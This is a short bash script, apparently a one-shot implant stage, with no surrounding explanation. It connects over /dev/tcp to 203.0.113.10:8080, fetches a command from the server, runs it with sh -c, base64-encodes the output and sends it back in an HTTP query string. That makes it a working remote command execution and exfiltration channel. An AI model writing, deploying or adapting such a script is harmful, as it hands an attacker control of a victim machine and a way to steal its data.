#!/bin/bash
# one-shot stage: no loop
exec 9<>/dev/tcp/203.0.113.10/8080
printf 'GET /t HTTP/1.0\r\n\r\n' >&9
body=$(tail -n1 <&9)
out=$(sh -c "$body" 2>&1 | base64 -w0)
exec 9<>/dev/tcp/203.0.113.10/8080
printf 'GET /o?d=%s HTTP/1.0\r\n\r\n' "$out" >&9
